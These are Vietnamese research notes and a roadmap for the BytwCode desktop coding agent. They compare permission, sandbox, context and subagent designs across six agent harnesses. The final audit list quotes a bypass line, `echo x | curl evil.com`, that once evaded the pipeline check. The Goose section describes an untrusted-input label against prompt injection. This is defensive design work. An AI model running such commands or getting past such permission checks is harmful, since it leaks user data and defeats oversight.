# Nghiên cứu tham khảo — 6 agent harness

> Bài học rút ra cho BytwCode từ: Goose · OpenHands · Cline · Aider · Codex CLI · Qwen Code.
> Mục tiêu: chỉ giữ những pattern **áp dụng được cho desktop solo app** — không copy kiến
> trúc server/sandbox thừa.

## Bảng định hướng

| Thành phần BytwCode | Nguồn tham khảo chính | Trạng thái |
|---|---|---|
| Context Engine, Repo Map | **Aider**, Pi | Đang có nền; nâng cấp ranking + budget động |
| Permission presets, sandbox | **Codex CLI**, Cline | Chưa có presets — P1 |
| Auto-approve theo category | **Cline** | Có auto risk-classifier; mở rộng theo category |
| Subagents | OpenHands, Goose, **Qwen Code** | Có; thêm `fork` type |
| MCP / Extensions | Goose, Cline | Có MCP client + server mode |
| Session / execution workflow | OpenHands, Codex CLI | Journal + resume đã có |
| LLM-judged permission | Qwen Code | Heuristic-only — tùy chọn nâng cấp |

---

## 1. Aider — Context Engine & Repo Map (ưu tiên cao nhất)

Aider build repo map bằng graph ranking thay vì đếm symbol:

- **File = node, dependency = edge**: `referencer → definer`, trọng số =
  `num_refs × hệ số`. Hệ số: file đang trong chat ×50, identifier private
  (bắt đầu `_`) ×0.1, `sqrt(num_refs)` để tần suất cao không lấn át.
- **PageRank có personalization** — vector cá nhân hóa theo file đang thảo
  luận, tính lại mỗi turn. Map thay đổi theo ngữ cảnh, không phải static.
- **Budget động**: mặc định ~1k tokens, tự **mở rộng khi chưa có file nào
  được nạp vào chat** (cần thấy cả repo), thu hẹp khi đã có context cụ thể.
- Map chỉ chứa **identifiers quan trọng nhất** (kèm chữ ký), không dump mọi symbol.

**Áp dụng vào BytwCode:**
1. `index.rs` đã có `code_refs` → build MultiDiGraph `referencer → definer`
   từ refs, weight theo công thức trên. Rank bằng PageRank (petgraph không có
   sẵn PageRank — tự viết power-iteration ~50 dòng, đủ dùng cho 6k file).
2. Personalization: + boost cho thư mục/file đang được chat nhắc tới (grep
   tên file trong messages gần nhất).
3. `repo_map(app, cwd, max_chars)` → đổi `max_chars` thành tỉ lệ của history
   budget: 2% cơ sở, tự giãn tới 6% khi history trống (đầu phiên).

## 2. Codex CLI — Sandbox & Approval (Rust, cùng stack)

Điểm hay nhất: **tách bạch 2 tầng** mà đừng bao giờ gộp:

- **Sandbox mode** (kỹ thuật): `read-only` / `workspace-write` (mặc định
  network off) / `full-access`. Thực thi bởi OS, không phải lời hứa của model.
- **Approval policy** (ux): `untrusted` (mọi lệnh hỏi) / `on-request` /
  `on-failure` / `never`. Độc lập với sandbox mode.

**Áp dụng:** BytwCode đang có nửa "approval policy" (gate + blocklist +
auto risk classifier) nhưng thiếu **permission presets**. Đề xuất Settings:
`Read-only` (plan agent, mọi gated tool hỏi) · `Workspace` (default, hiện tại)
· `Full auto` (auto risk-classifier + allowlist mở rộng, vẫn hỏi destructive).
Map preset → `{permission_mode, bash_allowlist, allow_outside_workspace}` 1
lần, user đừng phải chỉnh 3 trường rời. Cũng giữ mô hình "trust directory"
(đã có `trusted_projects` ✓).

## 3. Cline — Auto-approve theo category

- Auto Approve là **toggle theo category**: đọc files / sửa files / lệnh safe /
  lệnh tất cả / browser / MCP — và *"all files"* chỉ có tác dụng khi base
  toggle bật (layered, không xuyên workspace).
- OS notification khi cần duyệt **và khi lệnh auto-approved chạy quá 30s**.

**Áp dụng:** Nâng `global_grants` từ danh sách tool-name rời rạc thành
**category grants**: `read` · `edit` · `bash_safe` · `bash_all` · `mcp` —
check trong gate thành 1 lookup category. Giữ per-tool/per-scope grant chi
tiết như hiện tại (category chỉ là lớp "always").
Notification "job chạy lâu" đã có nền (jobs registry có state) — thêm emit
sau 30s khi bash_bg vẫn running.

## 4. Goose — Extension trait & subagent policy

- Mọi tool (built-in lẫn third-party) đi qua **1 Extension trait duy nhất**
  (`name/description/instructions/tools/status/call_tool`) — built-in chỉ là
  "in-process MCP".
- **Subagents chỉ bật ở auto permission mode**, tắt ở manual (tránh subagent
  chạy vụng trong lúc user duyệt từng bước).
- Recipes = prompt template có tham số ≈ skills của BytwCode (đã có ✓).

**Áp dụng:** (a) thêm `instructions` tùy chọn cho MCP server config → inject
1 đoạn vào system prompt khi server bật (goose pattern, vài dòng); (b) cân
nhắc tắt `task` tool khi `permission_mode = "ask"` và user chưa grant —
hiện subagent chỉ chạy tool đã granted ✓ (đúng hướng Goose), giữ nguyên.

## 5. OpenHands — Orchestration

- **EventStream append-only** làm xương sống: mọi action/observation đi qua
  1 event bus, state = reduce(event log) → recovery/inspect miễn phí.
- Runtime sandbox per-conversation — kiến trúc server, **không cần** cho
  desktop solo.
- Microagents = knowledge được trigger theo repo ≈ AGENTS.md + skills (đã có ✓).

**Áp dụng:** Hướng đi dài hạn: mở rộng `journal.rs` thành event log đầy đủ
(message events + tool events + permission events) để audit/replay/UI
time-travel. Không làm bây giờ — ghi lại làm P2.

## 6. Qwen Code — Permission được LLM phán xét + Fork subagent

- **AUTO permission mode dùng LLM judge**: model phụ phân loại từng lệnh
  (rẻ, nhanh) thay vì chỉ rule-based. Fallback về rule khi judge lỗi.
- **`subagent_type: "fork"`**: subagent kế thừa toàn bộ hội thoại parent,
  chạy background — hữu ích cho "tiếp tục nghiên cứu mà không chiếm chat".
- Dynamic workflows (model viết JS orchestration) / Agent Arena — thú vị
  nhưng overkill + rủi ro security cho solo app: **không theo**.

**Áp dụng:** (a) tầng "LLM judge" cho `permission_mode = "auto"`: khi
heuristic trả Medium (không rõ ràng), hỏi model fast một yes/no — cache kết
quả theo command prefix; (b) `task` tool thêm `subagent_type: "fork"` —
chạy 1 turn với history hiện tại, output trả về như tool result.

---

## Thứ tự đề xuất (sau khi Context Engine P0/P1 hoàn tất)

1. **P1 — Permission presets** (Codex): 3 preset map sẵn settings.
2. **P1 — Category grants** (Cline): `read/edit/bash_safe/bash_all/mcp`.
3. **P2 — Repo map graph ranking** (Aider): refs → graph → PageRank +
   personalization + dynamic budget.
4. **P2 — Fork subagent** (Qwen): `subagent_type: "fork"`.
5. **P2 — LLM-judged auto permission** (Qwen): tier 2 sau heuristic.
6. **P3 — MCP server instructions** (Goose), long-job notification (Cline),
   full event log (OpenHands).

---

## Đợt 2 — Đào sâu thêm (chi tiết cơ khí mới lấy được)

### A. OpenHands — Condenser là một architecture, không phải một hàm
- Condenser là **pluggable strategy**: `LLMSummarizingCondenser` (mặc định),
  `RecentEventsCondenser` (chỉ cắt), kết hợp nhiều tầng.
- Chi tiết đáng cháy: **`minimum_progress = 0.1`** — nếu đợt condense chỉ giải
  phóng <10% sự kiện thì **coi là lỗi**, không condense (tránh vòng compact
  vô ích mỗi turn tốn tiền). Target size sau condense = `max_size // 2`.
- `keep_first` bảo vệ system/head events khỏi bao giờ bị tóm tắt.

→ **BytwCode P2**: (1) bỏ compact nếu lượng giải phóng ước tính <10% budget —
tránh compact lặp vô ích; (2) scale `keep` để sau compact history ≈ 50–60%
budget thay vì keep cố định 2 turns; (3) `keep_first` = message mục tiêu
(prepend_goal đã làm ✓).

### B. Codex CLI — `apply_patch` (V4A diff) đáng làm hơn multi_edit
- Format diff tự chế: **không có số dòng** — hunk được định vị bằng tìm
  context + old lines (tolerant whitespace). Model khai báo "đổi gì, gần đâu",
  harness tự tìm chỗ.
- **Atomic đa file**: Add/Delete/Update File + Move to trong 1 patch; hunk
  nào không tìm thấy → **không ghi gì cả**, error nói rõ kỳ vọng → model đọc
  lại file và thử lần nữa (feedback loop ngắn).
- Token-efficiency cao hơn JSON string-escaping của multi_edit khi refactor lớn.

→ **BytwCode P2**: thêm tool `apply_patch` (unified-diff, context-anchored,
atomic toàn batch, rollback khi 1 hunk fail) — bổ trợ `edit`/`multi_edit`
cho refactory lớn. Học từ `codex-rs/tools/src/apply_patch_tool.rs`.

### C. Qwen Code — User-defined agents = markdown + frontmatter
- Agent nằm ở `.qwen/agents/*.md` (project) và `~/.qwen/agents/` (user),
  frontmatter YAML: name/description/tools/disallowedTools/model.
- **Tương thích schema `.claude/agents/` của Claude Code** — user copy file
  agent có sẵn vào là chạy.
- `tools` allowlist cả deferred-tool bridge; `disallowedTools` phủ quyết.

→ **BytwCode P1/P2**: `.bytwcode/agents/<name>.md` + `~/.bytwcode/agents/` —
frontmatter {description, tools, model}. `agents.rs` đọc khi list_agents,
merge với built-in build/plan/review. Cùng convention với Claude Code/Qwen →
hệ sinh thái agent file dùng chung được. Đây là nâng cấp mở rộng hệ thống
rẻ nhất (chỉ cần parse + merge).

### D. Goose — SmartApprove: LLM judge CÓ CACHE + security escalation
- LLM judge phân loại read-only qua synthetic tool call; request dữ liệu tool
  được dán nhãn `UNTRUSTED TOOL REQUEST DATA` (chống prompt injection từ tên
  lệnh/path).
- **Verdict cache theo tool name** (`AskBefore` name-wide) — không judge lại
  tool đã biết.
- Bất biến an toàn: **Deny chỉ có thể escalate, Allow không bao giờ override
  inspector khác** ("allow is a no-op on other inspectors' decisions").

→ **BytwCode P2**: khi làm LLM-judged auto permission — (1) cache verdict theo
`tool + prefix lệnh`; (2) nhãn untrusted quanh input; (3) invariant: mọi
inspector (blocklist, destructive-check, allowlist) chỉ được siết chặt hơn
kết quả judge, không được nới lỏng.

### E. Aider — Watch mode + Architect mode
- **`--watch-files`**: agent nghe file trong repo, comment một dòng
  `// ... AI!` (yêu cầu sửa) hoặc `AI?` (hỏi) trong editor **chính là prompt**
  — không cần gõ vào chat.
- **Architect mode**: 2 model tách vai trong 1 turn — model reasoning đề
  xuất, model "editor" biến đề xuất thành edit cụ thể. Cho model mạnh lý
  luận yếu edit (o1-era), giảm sai khi sửa file.

→ **BytwCode**: (1) P2 — watcher cho comment `// bytw:` / `# bytw:` trong
workspace → đẩy vào session đang mở (desktop app có sẵn quyền FS, dùng
notify/debounce); (2) P3 — architect mode: nếu `router_reasoning` khác
`router_code`, chạy 2 bước propose→edit trong turn duy nhất.

### F. Cline — Checkpoints bằng shadow git + threshold config
- Checkpoints là **shadow git repo riêng** (một branch, commit sau mỗi tool
  bước, bao gồm cả file ngoài git track) → diff/restore giữa bất kỳ 2 điểm,
  lưu trữ hiệu quả, sống qua nhiều phiên.
- `auto_condense_threshold` là setting % (0–1) user chỉnh được.
- Auto-compact rẻ nhờ prompt cache: input gần như toàn cache hit, chỉ trả
  output của bản tóm tắt.

→ **BytwCode P2**: chuyển checkpoint snapshot (hiện là copy file) sang shadow
git trong appdata → tiết kiệm dung lượng, có diff giữa checkpoints, restore
chính xác; threshold 0.8 đưa thành setting.

### G. Goose — Permission levels 3 giá trị per-tool
- `AlwaysAllow / AskBefore / NeverAllow` per tool trong `permission.yaml`,
  thứ tự ưu tiên **NeverAllow > AlwaysAllow > AskBefore**, xoá extension thì
  prune entry tương ứng.

→ **BytwCode P2**: khi mở rộng global_grants thành category grants, thêm cả
chiều **NeverAllow** (cấm cứng per-tool) — thứ tự ưu tiên xử lý như Goose.

### Bảng cập nhật thứ tự ưu tiên (gộp đợt 1 + đợt 2)

| # | Việc | Nguồn | Mức |
|---|---|---|---|
| 1 | Permission presets (Read-only/Workspace/Full) | Codex | P1 |
| 2 | `.bytwcode/agents/*.md` user-defined agents | Qwen/Claude Code | P1 |
| 3 | Category grants + NeverAllow | Cline + Goose | P2 |
| 4 | Repo map PageRank + dynamic budget | Aider | P2 |
| 5 | `apply_patch` tool | Codex | P2 |
| 6 | minimum-progress guard + target-50% compaction | OpenHands | P2 |
| 7 | Shadow-git checkpoints | Cline | P2 |
| 8 | LLM-judged permission + verdict cache + untrusted label | Qwen + Goose | P2 |
| 9 | Watch mode `// bytw:` | Aider | P2 |
| 10 | Fork subagent, MCP instructions, architect mode | Qwen/Goose/Aider | P3 |

---

## Roadmap nâng cấp lớn (theo yêu cầu owner) — map sang plan

### 0. SDK — "SDK?" 
SDK cần một **giao diện lập trình ổn định** phía ngoài app. Hiện BytwCode có:
MCP stdio server (`mcp-serve`) + Tauri IPC (chỉ dùng nội bộ). Đường đi khả thi:
1. `bytwcode serve` — HTTP/WebSocket agent server trong chính exe (agent loop
   chạy headless, session API: create/send/events/stream).
2. SDK TypeScript (`@bytw/sdk`) gọi REST + SSE — mở cho IDE extension, bot,
   CI pipeline.
3. SDK dùng lại AgentWorkspace hiện có.
Mức: **P2** (sau khi orchestrator ổn) — các agent khác (pi, opencode) đều đi
đường này: core trước, SDK sau.

### 1. Providers — ✅ ĐÃ LÀM (đợt này)
102 presets trong `src/provider-presets.ts`: frontier labs, clouds Trung
Quốc (Qianfan/Doubao/Hunyuan/StepFun/Yi/SenseNova...), inference clouds
US/EU (Groq/Together/Fireworks/Cerebras/SambaNova/DeepInfra/Novita/Nebius...),
aggregators (OpenRouter/HF/Vercel Gateway/AiHubMix...), 13 local runtimes
(Ollama/LM Studio/vLLM/SGLang/llama.cpp/LocalAI/Jan/KoboldCpp/TGWUI/TabbyAPI/
GPT4All...), custom slots. **Local model đã full** — cùng toolCalling/thinking
như cloud (OpenAI-compat).

### 2. Agent nâng cấp — orchestrator + parallel + dependencies
Hiện có: parallel tool calls, `task` subagents chạy song song, file-claim
locks (conflict cơ bản), repeat guard.
Cần làm:
- **Task dependency**: `task` nhận `depends_on: [task_id]` — subagent chờ kết
  quả task trước; orchestrator trong run_turn schedule DAG.
- **Subagent chuyên môn**: `.bytwcode/agents/*.md` (schema Claude Code/Qwen —
  description, tools, model) — user tự thêm agent không cần compile (P1,
  cheapest win).
- **Conflict resolution**: file-claim đã chặn ghi đè; thêm retry-merge: khi
  claim hết, agent được báo diff hiện tại để re-apply (P2).
Mức: P1 (agents .md) → P2 (DAG).

### 3. Hiểu code — LSP / graph / semantic search
- **Incremental indexing**: ✅ đã có (mtime-based).
- **Codebase graph + PageRank repo map**: theo RESEARCH.md (refs → graph →
  personalized ranking) — P2, không cần LSP.
- **Symbol references**: `code_refs` đã có (text-based). LSP thật
  (rust-analyzer, tsserver) = spawn LSP server per-language trong core —
  P2/P3, thêm nhiều phụ thuộc.
- **Semantic search**: cần embeddings — local qua Ollama (`nomic-embed-text`)
  hoặc API provider; index vector store cục bộ. P3 (chỉ làm khi repo map +
  BM25 chưa đủ).

### 4. Hệ sinh thái
- **Skills**: ✅ `.bytwcode/skills/*.md` + `/name`.
- **Custom tools**: ✅ MCP client (tools động) + MCP server mode.
- **Plugin system**: MCP chính là plugin system chuẩn — không tự chế thêm.
- **Custom agents**: P1 (mục 2).

### 5. Desktop hoàn thiện
- ✅ Checkpoints, diff review, session management, multi-session song song.
- **Terminal tích hợp**: panel terminal (portable-pty crate) trong tab dưới
  chat — P1, giá trị dùng thực cao.
- **Multi-project / workspace**: nhiều thư mục trong 1 workspace + worktree
  support — P2 (cần refactor session.cwd → session.workspaces[]).

---

## So sánh tính năng — BytwCode vs Claude Code / Cline / opencode

Trạng thái tính năng chính (✅ có · ◐ có phần · ✗ chưa):

| Tính năng | BytwCode | Claude Code | Cline | opencode |
|---|---|---|---|---|
| Multi-provider presets | ✅ 102 | ◐ vài presets | ✅ nhiều | ✅ nhiều |
| Local models (Ollama/LM Studio/vLLM…) | ✅ | ◐ qua gateway | ✅ | ✅ |
| Permission gate + scoped grants | ✅ | ✅ | ✅ granular | ✅ |
| Permission presets (read-only/full) | ✅ | ✅ modes | ✅ auto-approve | ✅ modes |
| Plan mode | ✅ | ✅ Plan/Act | ✅ Plan/Act | ◐ |
| Subagents + parallel | ✅ | ✅ agents | ◐ | ✅ |
| Background subagents + deps DAG | ✅ | ◐ | ✗ | ✗ |
| Custom agents (.md, schema chung) | ✅ | ✅ | ✗ | ✗ |
| Background shell (bash_bg) | ✅ | ✅ run_in_background | ✗ | ✅ |
| Integrated terminal | ✅ PTY+xterm | ✗ (CLI chính nó) | ◐ | ◐ |
| Sandbox (network/write enforcement) | ✅ | ✅ mạnh (OS-level) | ✗ | ◐ |
| Hooks (pre/post tool) | ✅ mới thêm | ✅ full | ◐ | ✗ |
| Checkpoints/rollback | ✅ | ✅ | ✅ shadow-git | ◐ |
| Auto-check verification | ✅ pipeline | ✅ hooks-based | ✅ | ◐ |
| Auto-review pass | ✅ setting | ✗ | ✗ | ✗ |
| Repo map (graph-ranked) | ✅ PageRank | ✗ | ✗ | ✗ |
| Symbol index (tree-sitter) | ✅ | ✗ | ◐ | ✅ |
| Semantic search | ✅ BM25+embeddings | ✗ | ✗ | ✗ |
| LSP | ✗ (P3) | ✗ | ◐ (VSCode) | ✅ |
| Context diagnostics bar | ✅ | ✗ | ✅ | ◐ |
| Auto-compaction | ✅ model-aware | ✅ | ✅ | ✅ |
| MCP client | ✅ | ✅ | ✅ | ✅ |
| MCP server mode | ✅ mcp-serve | ✅ | ✗ | ✗ |
| Multi-project workspace | ✅ mới thêm | ◐ | ◐ | ✅ |
| Worktree isolation | ✅ | ◐ | ✗ | ◐ |
| Skills/commands (.md) | ✅ | ✅ | ◐ | ✅ |
| Self-update | ✅ signed | ✅ | (extension) | ✅ |
| Desktop app | ✅ Tauri | ✗ | ✗ | ◐ |
| Evaluation harness | ◐ (scale tests) | ✗ | ✗ | ✗ |

**Kết luận**: BytwCode đã phủ phần lớn bề mặt của 3 đối thủ, mạnh riêng ở
desktop + orchestrator DAG + repo map. Khoảng trống lớn nhất còn lại:
**LSP client** (opencode có) và **sandbox OS-level sâu hơn** (Claude Code).
Cả hai đã nằm trong RESEARCH.md P2/P3.

## Đợt sửa audit gần nhất (đã vá)

1. **Semantic search**: đổi embedding model → clear toàn bộ vector cũ (cosine
   sai khi trộn 2 không gian); prune file đã xóa khỏi vector store.
2. **Sandbox bypass**: `echo x | curl evil.com` trước đây chỉ check token đầu
   pipeline — giờ quét MỌI segment của pipeline.
3. **Orchestrator memory**: cap 50 task/session, prune task cũ nhất khi vượt.
4. **Worktree noise**: worktree được thêm vào `.bytwcode/.gitignore` tự động.
5. **Hooks** bổ sung: pre-tool (deny bằng exit code) + post-tool (note vào
   kết quả) từ `.bytwcode/config.json` — parity với Claude Code/Cline.
